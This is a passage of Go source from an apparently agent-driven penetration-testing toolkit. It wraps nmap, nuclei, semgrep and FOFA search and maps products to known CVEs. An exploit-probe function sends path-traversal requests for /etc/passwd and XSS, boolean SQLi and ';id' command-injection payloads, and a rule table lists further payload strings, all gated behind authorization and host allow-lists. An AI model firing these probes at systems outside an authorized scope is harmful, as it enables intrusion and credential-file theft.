	} else if has("运维", "日志", "ssh", "主机", "服务器", "磁盘", "端口", "服务") {
		domain = "operations"
	} else if has("研究", "调研", "来源", "资料") {
		domain = "research"
	} else if has("文档", "docx", "pdf", "报告") {
		domain = "docs"
	}
	ui := has("页面", "ui", "前端", "截图", "博客", "浏览器")
	deploy := has("部署", "上线", "docker", "容器", "health", "端口")
	evidence := []string{"commands", "files"}
	if ui {
		evidence = append(evidence, "screenshot")
	}
	if domain == "red_team" {
		evidence = append(evidence, "poc_marker")
	}
	if deploy {
		evidence = append(evidence, "health")
	}
	return toJSON(map[string]any{"tool": "task_profile", "domain": domain, "ui_change": ui, "deploy_required": deploy, "evidence_required": evidence, "target_id": strings.TrimSpace(targetID), "request_chars": len([]rune(request))})
}

func runDomainPreflight(domain, targetID string, requiredPaths, requiredTools []string) (string, error) {
	root := strings.TrimSpace(os.Getenv("GOFLOW_DATA_ROOT"))
	if root == "" {
		root, _ = os.Getwd()
	}
	workspace := strings.TrimSpace(os.Getenv("GOFLOW_WORKSPACE_ROOT"))
	if workspace == "" {
		workspace = root
	}
	checks := []map[string]any{}
	add := func(name string, ok bool, detail string) {
		checks = append(checks, map[string]any{"name": name, "ok": ok, "detail": detail})
	}
	probe := filepath.Join(workspace, ".goflow-preflight-probe")
	if err := os.WriteFile(probe, []byte("ok"), 0o644); err != nil {
		add("workspace_writable", false, err.Error())
	} else {
		_ = os.Remove(probe)
		add("workspace_writable", true, workspace)
	}
	for _, raw := range requiredPaths {
		path := raw
		if !filepath.IsAbs(path) {
			path = filepath.Join(workspace, raw)
		}
		if _, err := os.Stat(path); err != nil {
			add("path:"+raw, false, err.Error())
		} else {
			add("path:"+raw, true, path)
		}
	}
	if strings.TrimSpace(targetID) != "" {
		targetPath := filepath.Join(root, "resources", "targets", strings.TrimSpace(targetID)+".json")
		data, err := os.ReadFile(targetPath)
		if err != nil {
			add("target:"+targetID, false, err.Error())
		} else {
			var target struct {
				ID            string `json:"id"`
				Enabled       bool   `json:"enabled"`
				CredentialRef string `json:"credential_ref"`
				HostKeySHA256 string `json:"host_key_sha256"`
			}
			if json.Unmarshal(data, &target) != nil {
				add("target:"+targetID, false, "invalid target json")
			} else if !target.Enabled {
				add("target:"+targetID, false, "target disabled")
			} else {
				add("target:"+targetID, true, targetPath)
				if strings.HasPrefix(target.CredentialRef, "secret://") {
					ref := strings.TrimPrefix(target.CredentialRef, "secret://")
					secretPath := filepath.Join(root, "secrets", filepath.FromSlash(ref))
					if _, err := os.Stat(secretPath); err != nil {
						add("credential:"+targetID, false, err.Error())
					} else {
						add("credential:"+targetID, true, secretPath)
					}
				}
				if strings.TrimSpace(target.HostKeySHA256) == "" {
					add("host_key:"+targetID, false, "missing host_key_sha256")
				} else {
					add("host_key:"+targetID, true, target.HostKeySHA256)
				}
			}
		}
	}
	for _, tool := range requiredTools {
		if _, err := exec.LookPath(tool); err != nil {
			add("tool:"+tool, false, "not on PATH")
		} else {
			add("tool:"+tool, true, tool)
		}
	}
	status := "ready"
	for _, check := range checks {
		if ok, _ := check["ok"].(bool); !ok {
			status = "blocked"
		}
	}
	return toJSON(map[string]any{"tool": "domain_preflight", "domain": domain, "status": status, "workspace": workspace, "checks": checks, "blocked_count": func() int {
		n := 0
		for _, c := range checks {
			if ok, _ := c["ok"].(bool); !ok {
				n++
			}
		}
		return n
	}()})
}

func runPOCLibrary(action, cve, product, version, pocPath, marker, evidence, status, exploitStatus, source, failureReason string, confidence float64, limit int) (string, error) {
	payload := map[string]any{"action": action, "cve": cve, "product": product, "version": version, "poc_path": pocPath, "marker": marker, "evidence": evidence, "status": status, "exploit_status": exploitStatus, "source": source, "limit": limit}
	data, _ := json.Marshal(payload)
	root := strings.TrimSpace(os.Getenv("GOFLOW_DATA_ROOT"))
	if root == "" {
		root, _ = os.Getwd()
	}
	script := filepath.Join(root, "scripts", "poc_library.py")
	if _, err := os.Stat(script); err != nil {
		return "", fmt.Errorf("poc_library.py not found under %s", root)
	}
	python := strings.TrimSpace(os.Getenv("GOFLOW_PYTHON"))
	if python == "" {
		python = "python"
	}
	cmd := exec.CommandContext(context.Background(), python, script)
	cmd.Dir = root
	cmd.Env = externalToolEnv()
	cmd.Stdin = strings.NewReader(string(data))
	out, err := cmd.CombinedOutput()
	if err != nil {
		return "", fmt.Errorf("poc library: %w: %s", err, strings.TrimSpace(string(out)))
	}
	return strings.TrimSpace(string(out)), nil
}

func runFOFASearch(ctx context.Context, query string, limit int, authorized bool) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before FOFA search")
	}
	email := strings.TrimSpace(os.Getenv("GOFLOW_FOFA_EMAIL"))
	key := strings.TrimSpace(os.Getenv("GOFLOW_FOFA_KEY"))
	if email == "" || key == "" {
		return toJSON(map[string]any{"tool": "fofa_search", "status": "not_configured", "configured": false, "message": "set GOFLOW_FOFA_EMAIL and GOFLOW_FOFA_KEY; fallback to default free web_search"})
	}
	if limit <= 0 || limit > 100 {
		limit = 20
	}
	q := base64.StdEncoding.EncodeToString([]byte(query))
	endpoint := fmt.Sprintf("https://fofa.info/api/v1/search/all?email=%s&key=%s&qbase64=%s&size=%d", url.QueryEscape(email), url.QueryEscape(key), url.QueryEscape(q), limit)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, endpoint, nil)
	if err != nil {
		return "", err
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 512*1024))
	return toJSON(map[string]any{"tool": "fofa_search", "status": fmt.Sprintf("http_%d", resp.StatusCode), "configured": true, "query": query, "body": string(body)})
}

func searchKnowledge(product, version, cve, query string, limit int) map[string]any {
	templates, err := loadKnowledgeTemplates()
	if err != nil {
		return map[string]any{"error": err.Error(), "templates": []any{}}
	}
	if limit <= 0 {
		limit = 20
	}
	terms := []string{}
	for _, term := range []string{product, version, cve, query} {
		if strings.TrimSpace(term) != "" {
			terms = append(terms, strings.ToLower(strings.TrimSpace(term)))
		}
	}
	matches := []map[string]any{}
	productKey := strings.ToLower(strings.TrimSpace(product))
	if fields := strings.Fields(productKey); len(fields) > 0 {
		productKey = fields[0]
	}
	for _, item := range templates {
		if productKey != "" && !strings.Contains(item.Text, productKey) {
			continue
		}
		score := 0
		if productKey != "" {
			score += 2
		}
		if version != "" && strings.Contains(item.Text, strings.ToLower(version)) {
			score += 5
		}
		if cve != "" && strings.Contains(item.Text, strings.ToLower(cve)) {
			score += 10
		}
		if query != "" && strings.Contains(item.Text, strings.ToLower(query)) {
			score += 1
		}
		if len(terms) > 0 && score == 0 {
			continue
		}
		matches = append(matches, map[string]any{"id": item.ID, "name": item.Name, "path": item.Path, "cves": item.CVEs, "match_score": score})
	}
	sort.Slice(matches, func(i, j int) bool { return matches[i]["match_score"].(int) > matches[j]["match_score"].(int) })
	if len(matches) > limit {
		matches = matches[:limit]
	}
	return map[string]any{"tool": "knowledge_search", "product": product, "version": version, "cve": cve, "query": query, "count": len(matches), "templates": matches}
}

func buildVulnCandidates(target string, services []vulnCandidateService, endpoints []vulnCandidateEndpoint, technologies []string) map[string]any {
	candidates := []map[string]any{}
	for _, svc := range services {
		if strings.TrimSpace(svc.Product) == "" {
			continue
		}
		lookup := lookupCVE(svc.Product, svc.Version)
		if list, ok := lookup["templates"].([]map[string]any); ok {
			for _, item := range list {
				candidates = append(candidates, map[string]any{
					"type": "cve", "target": target, "port": svc.Port,
					"product": svc.Product, "version": svc.Version,
					"template_id": item["template_id"], "title": item["title"],
					"reason":     "product/version matches built-in CVE catalog",
					"confidence": "high", "payloads": []string{},
				})
			}
		}
	}
	type rule struct {
		terms    []string
		kind     string
		payloads []string
		reason   string
	}
	rules := []rule{
		{[]string{"id", "user_id", "uid", "pid", "post_id"}, "sqli", []string{"'", "1 AND 1=1-- -", "1 AND 1=2-- -"}, "numeric/identifier parameter commonly used in SQL query"},
		{[]string{"name", "search", "q", "query", "keyword"}, "xss", []string{"<script>alert(1)</script>", "\"\"><img src=x onerror=alert(1)>"}, "reflected text parameter commonly rendered into HTML"},
		{[]string{"url", "next", "redirect", "return", "callback", "path"}, "ssrf", []string{"http://127.0.0.1:PORT/", "http://[OAST_DOMAIN]/"}, "URL-like parameter may fetch server-side resources"},
		{[]string{"file", "upload", "filename", "attachment"}, "file_upload", []string{"marker.txt", "marker.php.jpg"}, "file/upload parameter accepts user-controlled content"},
		{[]string{"cmd", "command", "exec", "shell"}, "command_injection", []string{";id", "|id", "$(id)"}, "command-like parameter may reach process execution"},
	}
	seen := map[string]bool{}
	add := func(kind, target, param, reason, confidence string, payloads []string) {
		key := kind + "|" + target + "|" + param
		if seen[key] {
			return
		}
		seen[key] = true
		candidates = append(candidates, map[string]any{"type": kind, "target": target, "parameter": param, "reason": reason, "confidence": confidence, "payloads": payloads, "template_ids": []string{}})
	}
	for _, ep := range endpoints {
		params := append([]string{}, ep.Params...)
		for _, form := range ep.Forms {
			params = append(params, form)
		}
		for _, raw := range params {
			name := strings.ToLower(strings.TrimSpace(raw))
			if name == "" {
				continue
			}
			for _, r := range rules {
				for _, term := range r.terms {
					if name == term || strings.Contains(name, term) {
						add(r.kind, firstNonEmpty(ep.URL, target), raw, r.reason, "medium", r.payloads)
						break
					}
				}
			}
		}
	}
	for _, tech := range technologies {
		lower := strings.ToLower(tech)
		if strings.Contains(lower, "juice") {
			add("sqli", target, "", "Juice Shop challenge surface commonly exposes SQLi/XSS endpoints", "medium", []string{"' OR 1=1--"})
		}
	}
	return map[string]any{"target": target, "candidate_count": len(candidates), "candidates": candidates}
}

func firstNonEmpty(values ...string) string {
	for _, v := range values {
		if strings.TrimSpace(v) != "" {
			return v
		}
	}
	return ""
}

func runExploitProbe(ctx context.Context, vulnType, baseURL, param string, allowedHosts []string, authorized bool, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before exploit probe")
	}
	parsed, err := validateURL(baseURL, allowedHosts, true)
	if err != nil {
		return "", err
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 15
	}
	client := &http.Client{Timeout: time.Duration(timeoutSeconds) * time.Second}
	do := func(rawURL string) (int, string, error) {
		req, reqErr := http.NewRequestWithContext(ctx, http.MethodGet, rawURL, nil)
		if reqErr != nil {
			return 0, "", reqErr
		}
		req.Header.Set("User-Agent", "GoFlow-ExploitProbe/1.0")
		resp, doErr := client.Do(req)
		if doErr != nil {
			return 0, "", doErr
		}
		defer resp.Body.Close()
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
		return resp.StatusCode, string(body), nil
	}
	status := "not_confirmed"
	evidence := []string{}
	httpStatus := 0
	switch vulnType {
	case "path_traversal":
		confirmedStatus := 0
		for _, path := range []string{"/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", "/.%2e/.%2e/.%2e/.%2e/etc/passwd"} {
			code, body, reqErr := do(strings.TrimRight(parsed.String(), "/") + path)
			httpStatus = code
			if reqErr != nil {
				evidence = append(evidence, reqErr.Error())
				continue
			}
			if strings.Contains(body, "root:x:0:0:") {
				status = "confirmed"
				confirmedStatus = code
				evidence = append(evidence, "passwd marker at "+path)
				break
			}
		}
		if confirmedStatus != 0 {
			httpStatus = confirmedStatus
		}
	case "xss_reflection":
		if strings.TrimSpace(param) == "" {
			return "", fmt.Errorf("param is required for xss_reflection")
		}
		marker := "gfxss9491"
		code, body, reqErr := do(parsed.String() + map[bool]string{true: "&", false: "?"}[strings.Contains(parsed.String(), "?")] + url.QueryEscape(param) + "=" + url.QueryEscape("<img src=x onerror="+marker+">"))
		httpStatus = code
		if reqErr != nil {
			evidence = append(evidence, reqErr.Error())
		} else if strings.Contains(body, marker) {
			status = "confirmed"
			evidence = append(evidence, "reflected marker "+marker)
		}
	case "sqli_boolean":
		if strings.TrimSpace(param) == "" {
			return "", fmt.Errorf("param is required for sqli_boolean")
		}
		base := parsed.String() + map[bool]string{true: "&", false: "?"}[strings.Contains(parsed.String(), "?")] + url.QueryEscape(param)
		_, trueBody, trueErr := do(base + "=" + url.QueryEscape("1' AND '1'='1"))
		_, falseBody, falseErr := do(base + "=" + url.QueryEscape("1' AND '1'='2"))
		if trueErr != nil || falseErr != nil {
			evidence = append(evidence, "request error")
		} else if absInt(len(trueBody)-len(falseBody)) > 20 {
			status = "confirmed"
			evidence = append(evidence, fmt.Sprintf("boolean length diff true=%d false=%d", len(trueBody), len(falseBody)))
		} else {
			evidence = append(evidence, "no significant boolean difference")
		}
	case "command_injection":
		if strings.TrimSpace(param) == "" {
			return "", fmt.Errorf("param is required for command_injection")
		}
		code, body, reqErr := do(parsed.String() + map[bool]string{true: "&", false: "?"}[strings.Contains(parsed.String(), "?")] + url.QueryEscape(param) + "=" + url.QueryEscape("127.0.0.1;id"))
		httpStatus = code
		if reqErr != nil {
			evidence = append(evidence, reqErr.Error())
		} else if strings.Contains(body, "uid=") {
			status = "confirmed"
			evidence = append(evidence, "uid marker reflected")
		}
	default:
		return "", fmt.Errorf("unsupported vuln_type %q", vulnType)
	}
	return toJSON(map[string]any{"tool": "exploit_probe", "vuln_type": vulnType, "base_url": parsed.String(), "http_status": httpStatus, "status": status, "evidence": evidence, "read_only": true})
}

func absInt(v int) int {
	if v < 0 {
		return -v
	}
	return v
}

func runPOCRetest(ctx context.Context, poc, baseURL string, allowedHosts []string, authorized bool, timeoutSeconds int) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before PoC retest")
	}
	parsed, err := validateURL(baseURL, allowedHosts, true)
	if err != nil {
		return "", err
	}
	scripts := map[string]string{
		"cve_2021_41773": "cve_2021_41773_retest.py",
		"cve_2017_12615": "cve_2017_12615_retest.py",
		"dvwa_web":       "dvwa_web_retest.py",
	}
	scriptName, ok := scripts[strings.ToLower(strings.TrimSpace(poc))]
	if !ok {
		return "", fmt.Errorf("unsupported poc %q", poc)
	}
	var scriptPath string
	roots := append([]string(nil), installRoots()...)
	for _, key := range []string{"GOFLOW_POC_ROOT", "GOFLOW_DATA_ROOT"} {
		if root := strings.TrimSpace(os.Getenv(key)); root != "" {
			roots = append([]string{root}, roots...)
		}
	}
	for _, root := range roots {
		candidate := filepath.Join(root, "examples", "red-team", "pocs", scriptName)
		if info, statErr := os.Stat(candidate); statErr == nil && !info.IsDir() {
			scriptPath = candidate
			break
		}
	}
	if scriptPath == "" {
		candidate := filepath.Join("examples", "red-team", "pocs", scriptName)
		if info, statErr := os.Stat(candidate); statErr == nil && !info.IsDir() {
			scriptPath = candidate
		}
	}
	if scriptPath == "" {
		return "", fmt.Errorf("poc script %s not found", scriptName)
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 30
	}
	python := strings.TrimSpace(os.Getenv("GOFLOW_PYTHON"))
	if python == "" {
		python = "python"
	}
	runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
	defer cancel()
	args := []string{scriptPath, "--base-url", parsed.String(), "--timeout", strconv.Itoa(timeoutSeconds)}
	command := exec.CommandContext(runCtx, python, args...)
	command.Env = externalToolEnv()
	stdout := &limitedBuffer{limit: 1 << 20}
	stderr := &limitedBuffer{limit: 64 << 10}
	command.Stdout = stdout
	command.Stderr = stderr
	runErr := command.Run()
	exitCode := 0
	if runErr != nil {
		exitCode = 1
		var exitErr *exec.ExitError
		if errors.As(runErr, &exitErr) {
			exitCode = exitErr.ExitCode()
		}
	}
	status := "confirmed"
	if exitCode != 0 {
		status = "not_confirmed"
	}
	return toJSON(map[string]any{
		"tool": "poc_retest", "poc": poc, "base_url": parsed.String(), "status": status,
		"exit_code": exitCode, "stdout": string(stdout.Bytes()), "stderr": string(stderr.Bytes()),
	})
}

func runNucleiTemplates(ctx context.Context, action, dir string, limit, timeoutSeconds int) (string, error) {
	spec := requireTool("nuclei")
	action = strings.ToLower(strings.TrimSpace(action))
	if action == "" {
		action = "list"
	}
	dir = strings.TrimSpace(dir)
	if dir == "" {
		dir = nucleiTemplatesDir()
	}
	if dir == "" {
		dir = filepath.Join(os.TempDir(), "goflow-nuclei-templates")
	}
	if timeoutSeconds <= 0 {
		timeoutSeconds = 600
	}
	if limit <= 0 {
		limit = 50
	}
	switch action {
	case "update":
		if err := os.MkdirAll(dir, 0o755); err != nil {
			return "", fmt.Errorf("create nuclei template dir: %w", err)
		}
		args := []string{"-ut", "-ud", dir, "-duc", "-silent"}
		output, err := runWithTimeout(ctx, spec.Path, args, time.Duration(timeoutSeconds)*time.Second, 2<<20)
		if err != nil {
			return "", fmt.Errorf("nuclei template update failed: %w", err)
		}
		return toJSON(map[string]any{"action": "update", "dir": dir, "output": strings.TrimSpace(string(output)), "updated": true})
	case "list":
		args := []string{"-tl", "-duc"}
		if info, statErr := os.Stat(dir); statErr == nil && info.IsDir() {
			args = append(args, "-t", dir)
		}
		output, err := runWithTimeout(ctx, spec.Path, args, time.Duration(timeoutSeconds)*time.Second, 8<<20)
		if err != nil {
			return "", fmt.Errorf("nuclei template list failed: %w", err)
		}
		lines := strings.Split(strings.TrimSpace(string(output)), "\n")
		filtered := make([]string, 0, len(lines))
		for _, line := range lines {
			line = strings.TrimSpace(line)
			if line != "" && !strings.HasPrefix(line, "[") && !strings.HasPrefix(strings.ToLower(line), "listing available") {
				filtered = append(filtered, line)
			}
		}
		if len(filtered) > limit {
			filtered = filtered[:limit]
		}
		return toJSON(map[string]any{"action": "list", "dir": dir, "count": len(lines), "returned": len(filtered), "templates": filtered})
	default:
		return "", fmt.Errorf("unsupported nuclei templates action %q", action)
	}
}

func runNuclei(ctx context.Context, input nucleiInput) ([]finding, error) {
	spec := requireTool("nuclei")
	if input.UpdateTemplates {
		if _, err := runNucleiTemplates(ctx, "update", "", 0, 600); err != nil {
			return nil, err
		}
	}
	parsed, err := validateURL(input.URL, input.AllowedHosts, input.Authorized)
	if err != nil {
		return nil, err
	}
	profile := normalizeNucleiProfile(input.Profile)
	severity := normalizeSeverity(input.Severity)
	rateFloor, rateDefault := nucleiRateProfile(profile)
	rate := clamp(input.RateLimit, rateFloor, 100, rateDefault)
	timeout := clamp(input.TimeoutSeconds, 5, 300, 60)
	maxFindings := clamp(input.MaxFindings, 1, 200, 100)
	args := []string{
		"-u", parsed.String(),
		"-jsonl", "-silent", "-no-color", "-nc",
		"-severity", strings.Join(severity, ","),
		"-rate-limit", strconv.Itoa(rate),
		"-timeout", strconv.Itoa(timeout),
		"-disable-update-check", "-stats=false",
	}
	if templates := nucleiTemplatesDir(); templates != "" {
		targets := nucleiProfileTargets(templates, profile)
		if len(targets) > 0 {
			for _, target := range targets {
				args = append(args, "-t", target)
			}
		} else {
			args = append(args, "-t", templates)
		}
	}
	if len(input.TemplateIDs) > 0 {
		if templates := nucleiTemplatesDir(); templates != "" {
			args = append(args, "-t", templates)
		}
		ids := make([]string, 0, len(input.TemplateIDs))
		for _, id := range input.TemplateIDs {
			id = strings.TrimSpace(id)
			if id != "" && !strings.ContainsAny(id, ",;|&><` \n\r") {
				ids = append(ids, id)
			}
		}
		if len(ids) > 0 {
			args = append(args, "-id", strings.Join(ids, ","))
		}
	}
	if len(input.TemplateIDs) == 0 {
		args = append(args, "-pt", "http", "-etags", "fuzz,dos,intrusive,brute-force")
	}
	output, err := runWithTimeout(ctx, spec.Path, args, time.Duration(nucleiBudgetSeconds(profile, timeout))*time.Second, 4<<20)
	if err != nil {
		return nil, err
	}
	return parseNucleiJSONL(output, maxFindings), nil
}

func parseNucleiJSONL(output []byte, max int) []finding {
	findings := make([]finding, 0, 16)
	scanner := bufio.NewScanner(bytes.NewReader(output))
	scanner.Buffer(make([]byte, 64*1024), 2<<20)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || !strings.HasPrefix(line, "{") {
			continue
		}
		var record struct {
			TemplateID  string   `json:"template-id"`
			MatcherName string   `json:"matcher-name"`
			MatchedAt   string   `json:"matched-at"`
			Extracted   []string `json:"extracted-results"`
			Info        struct {
				Name           string `json:"name"`
				Severity       string `json:"severity"`
				Classification struct {
					CWEID     []string `json:"cwe-id"`
					CVSSScore float64  `json:"cvss-score"`
				} `json:"classification"`
			} `json:"info"`
		}
		if json.Unmarshal([]byte(line), &record) != nil {
			continue
		}
		if record.TemplateID == "" {
			continue
		}
		findings = append(findings, finding{
			Template: record.TemplateID, Name: record.Info.Name,
			Severity:  strings.ToLower(record.Info.Severity),
			CWE:       record.Info.Classification.CWEID,
			CVSSScore: record.Info.Classification.CVSSScore,
			MatchedAt: record.MatchedAt, Matcher: record.MatcherName,
			Extracted: record.Extracted,
		})
		if len(findings) >= max {
			break
		}
	}
	sort.Slice(findings, func(i, j int) bool {
		return severityRank(findings[i].Severity) > severityRank(findings[j].Severity)
	})
	return findings
}

func lookupCVE(product, version string) map[string]any {
	product = strings.ToLower(strings.TrimSpace(product))
	version = strings.TrimSpace(version)
	type entry struct {
		product  string
		min      string
		max      string
		template string
		title    string
		cvss     float64
	}
	entries := []entry{
		{"apache http server", "2.4.49", "2.4.49", "CVE-2021-41773", "Apache 2.4.49 path traversal / LFI", 7.5},
		{"apache tomcat", "8.5.19", "8.5.19", "CVE-2017-12615", "Apache Tomcat 8.5.19 PUT JSP RCE", 8.1},
		{"spring framework", "5.2.0", "5.3.17", "CVE-2022-22965", "Spring4Shell", 9.8},
	}
	matches := []map[string]any{}
	for _, e := range entries {
		if product != "" && !strings.Contains(product, e.product) && !strings.Contains(e.product, product) {
			continue
		}
		if version != "" && (version < e.min || version > e.max) {
			continue
		}
		matches = append(matches, map[string]any{
			"product": e.product, "affected": e.min + " - " + e.max,
			"template_id": e.template, "title": e.title, "cvss_score": e.cvss,
		})
	}
	return map[string]any{"product": product, "version": version, "template_count": len(matches), "templates": matches}
}

func runNmap(ctx context.Context, input nmapInput) (map[string]any, error) {
	spec := requireTool("nmap")
	host, err := validateHost(input.Host, input.AllowedHosts, input.Authorized)
	if err != nil {
		return nil, err
	}
	ports := strings.TrimSpace(input.Ports)
	if ports == "" {
		ports = "1-1024"
	}
	if len(ports) > 64 {
		return nil, fmt.Errorf("ports expression is too long")
	}
	timeout := clamp(input.TimeoutSeconds, 10, 300, 90)
	args := []string{"-sT", "-Pn", "-T4", "--max-retries", "1", "--open", "-p", ports, "--host-timeout", strconv.Itoa(timeout) + "s", "-oG", "-", host}
	output, err := runWithTimeout(ctx, spec.Path, args, time.Duration(timeout+30)*time.Second, 2<<20)
	if err != nil {
		return nil, err
	}
	return map[string]any{"tool": "nmap", "host": host, "ports": parseNmapGreppable(output)}, nil
}

func parseNmapGreppable(output []byte) []map[string]string {
	ports := make([]map[string]string, 0, 16)
	scanner := bufio.NewScanner(bytes.NewReader(output))
	scanner.Buffer(make([]byte, 16*1024), 1<<20)
	for scanner.Scan() {
		line := scanner.Text()
		if !strings.HasPrefix(line, "Host:") || !strings.Contains(line, "Ports:") {
			continue
		}
		segment := line[strings.Index(line, "Ports:")+len("Ports:"):]
		for _, entry := range strings.Split(segment, ",") {
			fields := strings.Split(strings.TrimSpace(entry), "/")
			if len(fields) < 5 {
				continue
			}
			if strings.TrimSpace(fields[1]) != "open" {
				continue
			}
			ports = append(ports, map[string]string{
				"port": fields[0], "state": fields[1], "protocol": fields[2],
				"service": fields[4],
			})
		}
	}
	return ports
}

func runSemgrep(ctx context.Context, input semgrepInput) (string, error) {
	spec := requireTool("semgrep")
	path := strings.TrimSpace(input.Path)
	if path == "" {
		path = "."
	}
	absolute, err := filepath.Abs(path)
	if err != nil {
		return "", err
	}
	config := strings.TrimSpace(input.Config)
	if config == "" {
		config = "auto"
	}
	timeout := clamp(input.TimeoutSeconds, 10, 300, 120)
	maxFindings := clamp(input.MaxFindings, 1, 200, 100)
	args := []string{"--json", "--quiet", "--config", config, "--timeout", strconv.Itoa(timeout), absolute}
	output, err := runWithTimeout(ctx, spec.Path, args, time.Duration(timeout+30)*time.Second, 8<<20)
	if err != nil {
		return "", err
	}
	var parsed struct {
		Results []struct {
			CheckID string `json:"check_id"`
			Path    string `json:"path"`
			Start   struct {
				Line int `json:"line"`
			} `json:"start"`
			Extra struct {
				Message  string `json:"message"`
				Severity string `json:"severity"`
				Metadata struct {
					CWE []string `json:"cwe"`
				} `json:"metadata"`
			} `json:"extra"`
		} `json:"results"`
	}
	if err := json.Unmarshal(output, &parsed); err != nil {
		return "", fmt.Errorf("parse semgrep output: %w", err)
	}
	results := make([]map[string]any, 0, len(parsed.Results))
	for _, item := range parsed.Results {
		if len(results) >= maxFindings {
			break
		}
		results = append(results, map[string]any{
			"check_id": item.CheckID, "path": item.Path, "line": item.Start.Line,
			"severity": strings.ToLower(item.Extra.Severity), "message": item.Extra.Message,
			"cwe": item.Extra.Metadata.CWE,
		})
	}
	return toJSON(map[string]any{"tool": "semgrep", "finding_count": len(results), "findings": results})
}

func requireTool(name string) toolSpec {
	path := resolveToolPath(name, externalToolOverrides())
	if path == "" {
		return toolSpec{Name: name}
	}
	return toolSpec{Name: name, Path: path}
}

// resolveToolPath prefers an explicit override, then PATH, then a bundled copy
// shipped with the installation so a fresh install works without configuration.
func resolveToolPath(name string, overrides map[string]string) string {
	if path := strings.TrimSpace(overrides[name]); path != "" {
		return path
	}
	if bundled := bundledToolPath(name); bundled != "" {
		return bundled
	}
	if resolved, err := exec.LookPath(name); err == nil {
		return resolved
	}
	return ""
}

func bundledToolPath(name string) string {
	executable := name
	if runtime.GOOS == "windows" {
		executable += ".exe"
	}
	for _, root := range installRoots() {
		candidates := []string{
			filepath.Join(root, "tools", executable),
			filepath.Join(root, "..", "tools", executable),
			filepath.Join(root, "tools", name, executable),
			filepath.Join(root, "..", "tools", name, executable),
		}
		for _, candidate := range candidates {
			if info, err := os.Stat(candidate); err == nil && !info.IsDir() {
				return candidate
			}
		}
	}
	return ""
}

func installRoots() []string {
	roots := make([]string, 0, 2)
	if executable, err := os.Executable(); err == nil {
		roots = append(roots, filepath.Dir(executable))
	}
	if workingDir, err := os.Getwd(); err == nil {
		roots = append(roots, workingDir)
	}
	return roots
}

// externalToolEnv redirects TEMP/TMP into the task workspace. Sandboxed tool
// processes cannot always create directories under the user profile temp path,
// which made nuclei fail before it could start scanning.
func externalToolEnv() []string {
	env := os.Environ()
	root := strings.TrimSpace(os.Getenv("GOFLOW_WORKSPACE_ROOT"))
	if root == "" {
		root = strings.TrimSpace(os.Getenv("GOFLOW_DATA_ROOT"))
	}
	if root == "" {
		return env
	}
	dir := filepath.Join(root, ".goflow-tmp", "external-tools")
	if err := os.MkdirAll(dir, 0o700); err != nil {
		return env
	}
	env = append(env, "TEMP="+dir, "TMP="+dir, "TMPDIR="+dir)
	return env
}

func runWithTimeout(ctx context.Context, binary string, args []string, timeout time.Duration, maxBytes int64) ([]byte, error) {
	if strings.TrimSpace(binary) == "" {
		return nil, fmt.Errorf("required external tool is not installed; install it or set GOFLOW_EXTERNAL_TOOLS")
	}
	runCtx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	command := exec.CommandContext(runCtx, binary, args...)
	command.Env = externalToolEnv()
	stdout := &limitedBuffer{limit: maxBytes}
	stderr := &limitedBuffer{limit: 8 << 10}
	command.Stdout = stdout
	command.Stderr = stderr
	if err := command.Run(); err != nil {
		detail := strings.TrimSpace(string(stderr.Bytes()))
		if detail == "" {
			return nil, fmt.Errorf("%s failed: %w", filepath.Base(binary), err)
		}
		return nil, fmt.Errorf("%s failed: %w: %s", filepath.Base(binary), err, firstLine(detail))
	}
	return stdout.Bytes(), nil
}

type limitedBuffer struct {
	buffer bytes.Buffer
	limit  int64
}

func (b *limitedBuffer) Write(p []byte) (int, error) {
	remaining := b.limit - int64(b.buffer.Len())
	if remaining <= 0 {
		return len(p), nil
	}
	if int64(len(p)) > remaining {
		b.buffer.Write(p[:remaining])
		return len(p), nil
	}
	return b.buffer.Write(p)
}

func (b *limitedBuffer) Bytes() []byte {
	return b.buffer.Bytes()
}

func validateURL(raw string, allowed []string, authorized bool) (*url.URL, error) {
	if !authorized {
		return nil, fmt.Errorf("authorized_scope must be true before scanning")
	}
	parsed, err := url.Parse(strings.TrimSpace(raw))
	if err != nil || parsed.Host == "" {
		return nil, fmt.Errorf("target URL is invalid")
	}
	if parsed.Scheme != "http" && parsed.Scheme != "https" {
		return nil, fmt.Errorf("target URL must use http or https")
	}
	if !hostAllowed(parsed.Hostname(), allowed) {
		return nil, fmt.Errorf("host %q is not in allowed_hosts", parsed.Hostname())
	}
	return parsed, nil
}

func validateHost(raw string, allowed []string, authorized bool) (string, error) {
	if !authorized {
		return "", fmt.Errorf("authorized_scope must be true before scanning")
	}
	host := strings.ToLower(strings.TrimSpace(raw))
	if host == "" || strings.ContainsAny(host, "/\\;:") {
		return "", fmt.Errorf("host must be a plain hostname or IP")
	}
	if !hostAllowed(host, allowed) {
		return "", fmt.Errorf("host %q is not in allowed_hosts", host)
	}
	return host, nil
}

func hostAllowed(host string, allowed []string) bool {
	host = strings.ToLower(strings.TrimSpace(host))
	for _, item := range allowed {
		if host == strings.ToLower(strings.TrimSpace(item)) {
			return true
		}
	}
	return false
}

func normalizeSeverity(values []string) []string {
	allowed := map[string]bool{"info": true, "low": true, "medium": true, "high": true, "critical": true}
	result := make([]string, 0, len(values))
	seen := map[string]bool{}
	for _, value := range values {
		normalized := strings.ToLower(strings.TrimSpace(value))
		if !allowed[normalized] || seen[normalized] {
			continue
		}
		seen[normalized] = true
		result = append(result, normalized)
	}
	if len(result) == 0 {
		return []string{"low", "medium", "high", "critical"}
	}
	return result
}

func severityRank(value string) int {
	switch strings.ToLower(value) {
	case "critical":
		return 4
	case "high":
		return 3
	case "medium":
		return 2
	case "low":
		return 1
	default:
		return 0
	}
}

func clamp(value, minimum, maximum, fallback int) int {
	if value == 0 {
